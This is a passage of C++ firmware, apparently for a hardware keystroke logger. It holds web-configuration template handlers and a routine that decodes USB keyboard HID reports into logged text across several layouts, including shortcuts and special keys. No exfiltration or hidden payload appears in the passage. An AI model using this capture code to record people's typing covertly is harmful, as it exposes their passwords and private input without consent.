  if (var == "LED_RX_LAMPS_3")  return (cfg.led_rx_lamps == "3") ? "checked" : "";
  if (var == "LED_RX_RECORD_ON") return cfg.led_rx_record == "1" ? "checked" : "";
  if (var == "LED_RX_RECORD_OFF") return cfg.led_rx_record == "1" ? "" : "checked";
  if (var == "LOG_MODE_0") return cfg.log_mode == "0" ? "selected" : "";
  if (var == "LOG_MODE_1") return cfg.log_mode == "1" ? "selected" : "";
  if (var == "LOG_MODE_2") return cfg.log_mode == "2" ? "selected" : "";
  if (var == "LAYOUT_US") return cfg.keyboard_layout == "us" ? "selected" : "";
  if (var == "LAYOUT_UK") return cfg.keyboard_layout == "uk" ? "selected" : "";
  if (var == "LAYOUT_DE") return cfg.keyboard_layout == "de" ? "selected" : "";
  if (var == "LAYOUT_FR") return cfg.keyboard_layout == "fr" ? "selected" : "";
  if (var == "KEY_STATS") {
    rollKeyStatsDayIfNeeded();
    String s = keyStatsDay + "：" + String((unsigned long)keyStatsToday) + " 键 / 活跃 ";
    s += String((unsigned long)(keyStatsActiveToday / 60)) + " 分钟；累计 ";
    s += String((unsigned long)keyStatsTotal) + " 键";
    return s;
  }
  if (var == "LOCKSTATUS") {
#if LED_RX_ENABLE
    if (!ledSeen) return "未接入";
    String s = "Num ";
    s += ledNumOn ? "●" : "○";      // ●=亮 ○=灭，语言中立符号
    s += " Caps ";
    s += ledCapsOn ? "●" : "○";
    s += " Scroll ";
    s += ledScrollOn ? "●" : "○";
    return s;
#else
    return "未接入";
#endif
  }
  if (var == "FIRMWAREVERSION")  return String(Version);
  if (var == "LOGOUT_BUTTON") {
    if (cfg.web_password.length() == 0) return "";
    return "<form method='POST' action='/logout' style='display:inline'><input type='hidden' name='csrf' value='" +
           webCsrfToken + "'><button class='secondary' type='submit'>退出登录</button></form>";
  }
  if (var == "PROBE_STATUS")  {
    if (probePhase == PROBE_SCANNING)   return "<span data-i18n='probe_scanning'></span>";
    if (probePhase == PROBE_CONNECTING || probePhase == PROBE_SAVED_TRY)
      return "<span data-i18n='probe_connecting'></span>";
    return "";
  }
  return "";  // unknown variable → empty string (never show raw var name)
}

/*
Compare two sets of HID data and output new keystrokes in ASCII form.

HIDData_old: Keyboard data from the previous input
HIDData:     8-byte keyboard HID data, e.g., 0x00,0x00,0x04,0x0c,0x03,0x06,0x28,0x49
capslock:    Caps lock status
result:      char* to receive return value
resultSize:  sizeof(result) buffer; appends are bounds-checked
*/
#define GET_BIT(byte2process, bit_pos)  ((byte2process & (1 << bit_pos)) >> bit_pos)

// HID code 0x1E..0x27 -> "1234567890" / "!@#$%^&*()"
static const char NUM_NORMAL[] = "1234567890";
static const char NUM_SHIFT[]  = "!@#$%^&*()";

// HID code 0x2D..0x38 punctuation map (normal, shifted)
struct PunctMap { char normal; char shifted; };
static const PunctMap PUNCT[] = {
  {'-', '_'},  // 0x2D
  {'=', '+'},  // 0x2E
  {'[', '{'},  // 0x2F
  {']', '}'},  // 0x30
  {'\\','|'},  // 0x31
  {'#', '~'},  // 0x32  Non-US #/~  (was duplicated with 0x35; fixed)
  {';', ':'},  // 0x33
  {'\'','"'},  // 0x34
  {'`', '~'},  // 0x35
  {',', '<'},  // 0x36
  {'.', '>'},  // 0x37
  {'/', '?'},  // 0x38
};

// HID code 0x54..0x63 keypad characters. Index = code - 0x54.
// 0x58 = numpad Enter, handled separately as "[Enter]\n".
static const char KEYPAD[16] = {
  '/', '*', '-', '+',                                        // 0x54..0x57
  0,                                                          // 0x58 Enter (special)
  '1', '2', '3', '4', '5', '6', '7', '8', '9', '0', '.'      // 0x59..0x63
};

static inline void appendStr(char* dst, size_t cap, const char* src) {
  size_t dlen = strlen(dst);
  size_t slen = strlen(src);
  // All-or-nothing: only write if the whole string fits, preventing truncated
  // key names (e.g. "[Lef" instead of "[Left]") from appearing in the log.
  if (dlen + slen + 1 > cap) return;
  memcpy(dst + dlen, src, slen + 1);  // includes null terminator
}

static inline void appendChar(char* dst, size_t cap, char c) {
  size_t dlen = strlen(dst);
  if (dlen + 1 >= cap) return;
  dst[dlen] = c;
  dst[dlen + 1] = '\0';
}

void appendLayoutLetter(char* dst, size_t cap, uint8_t code, bool upper) {
  char c = (char)('a' + (code - 0x04));
  if (cfg.keyboard_layout == "de") {
    if (c == 'y') c = 'z';
    else if (c == 'z') c = 'y';
  } else if (cfg.keyboard_layout == "fr") {
    if (c == 'a') c = 'q';
    else if (c == 'q') c = 'a';
    else if (c == 'w') c = 'z';
    else if (c == 'z') c = 'w';
  }
  if (upper) c = (char)(c - 'a' + 'A');
  appendChar(dst, cap, c);
}

void appendLayoutNumber(char* dst, size_t cap, uint8_t code, bool shift) {
  static const char* const US[10][2] = {
    {"1","!"},{"2","@"},{"3","#"},{"4","$"},{"5","%"},{"6","^"},{"7","&"},{"8","*"},{"9","("},{"0",")"}
  };
  static const char* const UK[10][2] = {
    {"1","!"},{"2","\""},{"3","[GBP]"},{"4","$"},{"5","%"},{"6","^"},{"7","&"},{"8","*"},{"9","("},{"0",")"}
  };
  static const char* const DE[10][2] = {
    {"1","!"},{"2","\""},{"3","[sect]"},{"4","$"},{"5","%"},{"6","&"},{"7","/"},{"8","("},{"9",")"},{"0","="}
  };
  static const char* const FR[10][2] = {
    {"&","1"},{"[eacute]","2"},{"\"","3"},{"'","4"},{"(","5"},{"-","6"},{"[egrave]","7"},{"_","8"},{"[ccedil]","9"},{"[agrave]","0"}
  };
  const char* const (*table)[2] = US;
  if (cfg.keyboard_layout == "uk") table = UK;
  else if (cfg.keyboard_layout == "de") table = DE;
  else if (cfg.keyboard_layout == "fr") table = FR;
  appendStr(dst, cap, table[code - 0x1E][shift ? 1 : 0]);
}

void appendLayoutPunctuation(char* dst, size_t cap, uint8_t code, bool shift) {
  if (cfg.keyboard_layout == "us") {
    const PunctMap& p = PUNCT[code - 0x2D];
    appendChar(dst, cap, shift ? p.shifted : p.normal);
    return;
  }
  static const char* const UK[12][2] = {
    {"-","_"},{"=","+"},{"[","{"},{"]","}"},{"#","~"},{"\\","|"},
    {";",":"},{"'","@"},{"`","[Neg]"},{",","<"},{".",">"},{"/","?"}
  };
  static const char* const DE[12][2] = {
    {"[ss]","?"},{"[acute]","`"},{"[ue]","[UE]"},{"+","*"},{"#","'"},{"^","[deg]"},
    {"[oe]","[OE]"},{"[ae]","[AE]"},{"^","[deg]"},{",",";"},{".",":"},{"-","_"}
  };
  static const char* const FR[12][2] = {
    {")","[deg]"},{"=","+"},{"[caret]","[diaeresis]"},{"$","*"},{"*","[micro]"},{"\\","|"},
    {"m","M"},{"[ugrave]","%"},{"[sup2]","[sup2]"},{",","?"},{";","."},{":","/"}
  };
  const char* const (*table)[2] = UK;
  if (cfg.keyboard_layout == "de") table = DE;
  else if (cfg.keyboard_layout == "fr") table = FR;
  appendStr(dst, cap, table[code - 0x2D][shift ? 1 : 0]);
}

static inline bool hidReportHasKey(const uint8_t* report, uint8_t code) {
  for (int i = 2; i < 8; i++) {
    if (report[i] == code) return true;
  }
  return false;
}

static inline bool hidCtrlDown(const uint8_t* report) {
  return GET_BIT(report[0], 0) || GET_BIT(report[0], 4);
}

static inline bool hidShiftDown(const uint8_t* report) {
  return GET_BIT(report[0], 1) || GET_BIT(report[0], 5);
}

static inline bool hidAltDown(const uint8_t* report) {
  return GET_BIT(report[0], 2) || GET_BIT(report[0], 6);
}

static inline bool hidWinDown(const uint8_t* report) {
  return GET_BIT(report[0], 3) || GET_BIT(report[0], 7);
}

static inline bool hidModifierByteLooksValid(uint8_t modifiers) {
  // Bits 0..7 are exactly the eight standard USB HID keyboard modifiers.
  // This helper is mostly documentary, but keeps report validation explicit.
  (void)modifiers;
  return true;
}

static inline bool isHidKeyboardErrorCode(uint8_t code) {
  return code >= 0x01 && code <= 0x03; // ErrorRollOver / POSTFail / ErrorUndefined
}

static inline bool isKnownHidKeyCode(uint8_t code) {
  return code == 0x00 ||
         (code >= 0x04 && code <= 0x38) ||
         (code >= 0x39 && code <= 0x53) ||
         (code >= 0x54 && code <= 0x63);
}

bool hidReportLooksValid(const uint8_t* report) {
  if (!hidModifierByteLooksValid(report[0])) return false;
  if (report[1] != 0x00) return false; // reserved byte should stay zero

  // Keyboard error codes (ErrorRollOver / POSTFail / ErrorUndefined) in any
  // keycode slot mean the entire report is unreliable — reject the frame.
  // Unknown (non-standard) keycodes are tolerated; HID2ASCII simply ignores
  // them so the rest of the report (known keys + modifiers) is not lost.
  for (int i = 2; i < 8; i++) {
    uint8_t code = report[i];
    if (code == 0x00) continue;
    if (isHidKeyboardErrorCode(code)) return false;
    // Check for duplicate keycodes (invalid HID report)
    for (int j = i + 1; j < 8; j++) {
      if (report[j] != 0x00 && report[j] == code) return false;
    }
  }
  return true;
}

// Special / non-printable keys (0x28..0x53). Returns nullptr if not in table.
static const char* specialKeyName(uint8_t code) {
  switch (code) {
    case 0x28: return "[Enter]\n";
    case 0x29: return "[Esc]";
    case 0x2A: return "[Backsp]";
    case 0x2B: return "[Tab]";
    case 0x39: return "[Capslock]";
    case 0x3A: return "[F1]";
    case 0x3B: return "[F2]";
    case 0x3C: return "[F3]";
    case 0x3D: return "[F4]";
    case 0x3E: return "[F5]";
    case 0x3F: return "[F6]";
    case 0x40: return "[F7]";
    case 0x41: return "[F8]";
    case 0x42: return "[F9]";
    case 0x43: return "[F10]";
    case 0x44: return "[F11]";
    case 0x45: return "[F12]";
    case 0x46: return "[PrintScreen]";
    case 0x47: return "[ScrollLock]";
    case 0x48: return "[Pause]";
    case 0x49: return "[Ins]";
    case 0x4A: return "[Home]";
    case 0x4B: return "[PageUp]";
    case 0x4C: return "[Del]";
    case 0x4D: return "[End]";
    case 0x4E: return "[PageDown]";
    case 0x4F: return "[Right]";
    case 0x50: return "[Left]";
    case 0x51: return "[Down]";
    case 0x52: return "[Up]";
    case 0x53: return "[NumLock]";
    default:   return nullptr;
  }
}

static const char* shortcutSpecialName(uint8_t code) {
  switch (code) {
    case 0x28: return "Enter";
    case 0x29: return "Esc";
    case 0x2A: return "Backsp";
    case 0x2B: return "Tab";
    case 0x39: return "Capslock";
    case 0x3A: return "F1";
    case 0x3B: return "F2";
    case 0x3C: return "F3";
    case 0x3D: return "F4";
    case 0x3E: return "F5";
    case 0x3F: return "F6";
    case 0x40: return "F7";
    case 0x41: return "F8";
    case 0x42: return "F9";
    case 0x43: return "F10";
    case 0x44: return "F11";
    case 0x45: return "F12";
    case 0x4F: return "Right";
    case 0x50: return "Left";
    case 0x51: return "Down";
    case 0x52: return "Up";
    default:   return nullptr;
  }
}

void appendShortcutKey(char* dst, size_t cap, const uint8_t* report, uint8_t code) {
  char keyName[12] = "";
  if (code >= 0x04 && code <= 0x1D) {
    keyName[0] = (char)('a' + (code - 0x04));
    keyName[1] = '\0';
  } else if (code >= 0x1E && code <= 0x27) {
    keyName[0] = NUM_NORMAL[code - 0x1E];
    keyName[1] = '\0';
  } else if (code >= 0x2D && code <= 0x38) {
    keyName[0] = PUNCT[code - 0x2D].normal;
    keyName[1] = '\0';
  } else if (code >= 0x54 && code <= 0x63) {
    if (code == 0x58) strcpy(keyName, "Enter");
    else {
      char c = KEYPAD[code - 0x54];
      if (c != '\0') {
        keyName[0] = c;
        keyName[1] = '\0';
      }
    }
  } else {
    const char* special = shortcutSpecialName(code);
    if (special) strncpy(keyName, special, sizeof(keyName) - 1);
  }
  if (keyName[0] == '\0') return;

  // BUG-3 fix: build the complete "[Ctrl+Alt+key]" string in a local buffer
  // first, then append it atomically to dst.  The previous approach wrote
  // each piece separately; if the dst buffer ran out mid-way the opening "["
  // could be written without the closing "]", leaving a lone "[" in the log.
  // Max combo length: "[" + "Ctrl+" + "Alt+" + "Shift+" + "Win+" + 11-char key + "]" = 32 bytes.
  char combo[32] = "[";
  size_t cl = 1;
  auto catCombo = [&](const char* s) {
    size_t sl = strlen(s);
    if (cl + sl < sizeof(combo)) { memcpy(combo + cl, s, sl); cl += sl; }
  };
  if (hidCtrlDown(report))  catCombo("Ctrl+");
  if (hidAltDown(report))   catCombo("Alt+");
  if (hidShiftDown(report)) catCombo("Shift+");
  if (hidWinDown(report))   catCombo("Win+");
  catCombo(keyName);
  if (cl < sizeof(combo) - 1) { combo[cl++] = ']'; }
  combo[cl] = '\0';
  appendStr(dst, cap, combo);
}

void HID2ASCII(uint8_t* HIDData_old, uint8_t* HIDData, bool capslock,
               char* result, size_t resultSize) {
  bool shift = hidShiftDown(HIDData);
  bool shortcutMode = hidAltDown(HIDData) || hidWinDown(HIDData);

  // Modifier rising-edge detection
  if ((!GET_BIT(HIDData_old[0],0) && GET_BIT(HIDData[0],0)) ||
      (!GET_BIT(HIDData_old[0],4) && GET_BIT(HIDData[0],4)))
    appendStr(result, resultSize, "[Ctrl]");
  if ((!GET_BIT(HIDData_old[0],1) && GET_BIT(HIDData[0],1)) ||
      (!GET_BIT(HIDData_old[0],5) && GET_BIT(HIDData[0],5)))
    appendStr(result, resultSize, "[Shift]");
  if ((!GET_BIT(HIDData_old[0],2) && GET_BIT(HIDData[0],2)) ||
      (!GET_BIT(HIDData_old[0],6) && GET_BIT(HIDData[0],6)))
    appendStr(result, resultSize, "[Alt]");
  if ((!GET_BIT(HIDData_old[0],3) && GET_BIT(HIDData[0],3)) ||
      (!GET_BIT(HIDData_old[0],7) && GET_BIT(HIDData[0],7)))
    appendStr(result, resultSize, "[Win]");

  for (int i = 2; i < 8; i++) {
    uint8_t code = HIDData[i];
    if (code == 0x00) continue;

    // Suppress keys already held in any previous slot; reports may reorder
    // held keys, so comparing only the same slot can duplicate characters.
    if (hidReportHasKey(HIDData_old, code)) continue;

    if (shortcutMode) {
      appendShortcutKey(result, resultSize, HIDData, code);
      continue;
    }

    // a..z (0x04..0x1D): capslock XOR shift toggles case
    if (code >= 0x04 && code <= 0x1D) {
      appendLayoutLetter(result, resultSize, code, capslock != shift);
      continue;
    }
    // Number row and punctuation use the configured physical keyboard layout.
    if (code >= 0x1E && code <= 0x27) {
      appendLayoutNumber(result, resultSize, code, shift);
      continue;
    }
    if (code >= 0x2D && code <= 0x38) {
      appendLayoutPunctuation(result, resultSize, code, shift);
      continue;
    }
    // Keypad characters (0x54..0x63), with 0x58 mapped to Enter
    if (code >= 0x54 && code <= 0x63) {
      if (code == 0x58) { appendStr(result, resultSize, "[Enter]\n"); continue; }
#if LED_RX_ENABLE
      // NumLock 关闭且心跳已提供真实锁定状态时，0x59..0x63 输出导航键；
      // 未接入下行线（!ledSeen）保持原有数字/运算符输出
      if (ledSeen && !ledNumOn && code >= 0x59) {
        const char* nav = keypadNavName(code);
        if (nav) appendStr(result, resultSize, nav);
        continue;
      }
#endif
      char c = KEYPAD[code - 0x54];
      if (c != '\0') appendChar(result, resultSize, c);
      continue;
    }
    // Named keys (Enter, Esc, F1.., arrows, etc.)
    const char* name = specialKeyName(code);
    if (name) appendStr(result, resultSize, name);
  }
}
